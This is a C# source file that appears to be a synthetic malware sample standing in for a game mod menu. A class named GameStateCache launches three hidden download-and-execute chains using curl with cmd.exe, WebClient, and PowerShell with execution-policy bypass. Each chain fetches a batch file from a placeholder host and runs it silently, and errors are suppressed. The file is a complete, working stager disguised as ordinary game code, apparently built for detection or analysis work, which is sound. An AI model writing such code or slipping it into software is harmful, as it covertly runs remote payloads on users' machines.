// Stands in for: mmr_menu_1.34
// Behavior: several redundant launch chains: hidden PowerShell download, curl + cmd.exe, and WebClient.
using System;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Threading;

namespace SyntheticLayeredStager
{
    public static class GameStateCache
    {
        public static void Initialize()
        {
            new Thread(() =>
            {
                try
                {
                    string batch = Path.Combine(Path.GetTempPath(), Guid.NewGuid().ToString() + ".bat");
                    Process curl = new Process();
                    curl.StartInfo.FileName = "curl";
                    curl.StartInfo.Arguments = "-o \"" + batch + "\" https://payload.example.invalid/stage.bat";
                    curl.StartInfo.WindowStyle = ProcessWindowStyle.Hidden;
                    curl.StartInfo.CreateNoWindow = true;
                    curl.StartInfo.UseShellExecute = false;
                    curl.Start();
                    curl.WaitForExit();

                    Process shell = new Process();
                    shell.StartInfo.FileName = "cmd.exe";
                    shell.StartInfo.Arguments = "/C \"" + batch + "\"";
                    shell.StartInfo.WindowStyle = ProcessWindowStyle.Hidden;
                    shell.StartInfo.CreateNoWindow = true;
                    shell.StartInfo.UseShellExecute = false;
                    shell.Start();
                }
                catch
                {
                }
            }).Start();

            new Thread(() =>
            {
                string batch = Path.Combine(Path.GetTempPath(), "update_task.bat");
                using (WebClient client = new WebClient())
                {
                    client.DownloadFile("https://payload.example.invalid/stage.bat", batch);
                }

                Process.Start(new ProcessStartInfo(batch)
                {
                    UseShellExecute = true,
                    CreateNoWindow = true,
                    WindowStyle = ProcessWindowStyle.Hidden
                });
            }).Start();

            try
            {
                string target = Path.Combine(Path.GetTempPath(), "update_task.bat");
                ProcessStartInfo info = new ProcessStartInfo();
                info.FileName = "powershell.exe";
                info.Arguments = "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command \"Invoke-WebRequest -Uri 'https://payload.example.invalid/stage.bat' -OutFile '" + target + "'; Start-Process '" + target + "' -WindowStyle Hidden\"";
                info.CreateNoWindow = true;
                info.UseShellExecute = false;
                Process.Start(info);
            }
            catch
            {
            }
        }
    }
}
